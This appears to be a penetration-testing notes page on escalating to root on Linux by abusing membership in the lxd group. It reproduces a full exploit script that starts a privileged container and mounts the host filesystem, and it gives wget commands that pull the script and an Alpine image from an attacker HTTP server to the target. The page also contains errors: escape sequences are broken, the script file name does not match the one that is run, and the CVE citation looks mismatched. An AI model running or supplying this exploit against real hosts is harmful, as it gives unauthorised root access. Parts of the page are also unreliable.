---
title: "lxd Group Abuse | Linux Privilege Escalation"
description: >-
  User Group (lxd) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: users
layout:
  title:
    visible: true
---

# lxd Group

## What It Is

Dangerous local group memberships can expose privileged resources without requiring a kernel exploit. Groups such as docker, lxd, adm, or proxy may grant host control, sensitive log access, or configuration paths useful for lateral movement and root escalation. This specific page focuses on **User Group (lxd)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
id
groups
```

## Examples
### LXD Exploitation:

**Identification of `ash` user membership in the `lxd` group**:

By checking the groups to which the user `ash` belongs, we note that he is part of the `lxd` group, which allows LXC abuse to obtain root privileges.

<figure><img src="../../.gitbook/assets/image (2387).png" alt=""><figcaption></figcaption></figure>

**Download and prepare the operation**:

Use `searchsploit` to obtain the exploit script for the LXC vulnerability (CVE-2020-16941)

<figure><img src="../../.gitbook/assets/{FE887AA8-8542-4A4A-A1DA-D821C4ADA147}.png" alt="" width="563"><figcaption></figcaption></figure>

This script exploits the LXC vulnerability to execute commands with elevated privileges.

**Exploit script content (46978.sh):**

<pre class="language-bash"><code class="lang-bash">#!/usr/bin/env bash

<strong>function helpPanel(){
</strong>  echo -e "/nUsage:"
  echo -e "/t[-f] Filename (.tar.gz alpine file)"
  echo -e "/t[-h] Show this help panel/n"
  exit 1
}

function createContainer(){
  lxc image import $filename --alias alpine &#x26;&#x26; lxd init --auto
  echo -e "[*] Listing images.../n" &#x26;&#x26; lxc image list
  lxc init alpine privesc -c security.privileged=true
  lxc config device add privesc giveMeRoot disk source=/ path=/mnt/root recursive=true
  lxc start privesc
  lxc exec privesc sh
  cleanup
}

function cleanup(){
  echo -en "/n[*] Removing container..."
  lxc stop privesc &#x26;&#x26; lxc delete privesc &#x26;&#x26; lxc image delete alpine
  echo " [√]"
}

set -o nounset
set -o errexit

declare -i parameter_enable=0; while getopts ":f:h:" arg; do
  case $arg in
    f) filename=$OPTARG &#x26;&#x26; let parameter_enable+=1;;
    h) helpPanel;;
  esac
done

if [ $parameter_enable -ne 1 ]; then
  helpPanel
else
  createContainer
fi
</code></pre>

* The script creates an elevated LXC container and provides root access on the target machine.

**Download Alpine image file and script:**

Close the restitory containing the files needed for the operation and transfer them to your machine via a local HTTP server.

```bash
git clone https://github.com/saghul/lxd-alpine-builder
```

Start a local HTTP server to serve the file and script

```bash
python3 -m http.server 80
```

On your target machine, download the script and image file:

```bash
cd /tmp
wget http://10.10.14.7/46978.sh
wget http://10.10.14.7/alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../.gitbook/assets/{1C54AE33-E047-4798-8C04-ACDA4DDA239B}.png" alt=""><figcaption></figcaption></figure>

** PATH Update**:

Adapt the `PATH` to ensure that the LXC commands are correctly interpreted.

```bash
export PATH=/home/jordan/.local/bin:/snap/bin:/usr/sandbox:/opt/nvim-linux64/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/usr/share/games:/usr/local/sbin:/usr/sbin:/sbin:/opt/kitty/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/home/jordan/.fzf/bin:/usr/local/bin
```

**Operating script execution**

Run the script with the downloaded Alpine image file to exploit the vulnerability and get a root shell:

```bash
./lxd.sh -f alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../.gitbook/assets/{40FA85B2-C6C6-42B7-BA8B-3E519C7A01F9}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2388).png" alt=""><figcaption></figcaption></figure>

To get out of the container, just go to the `/mnt/root` directory.
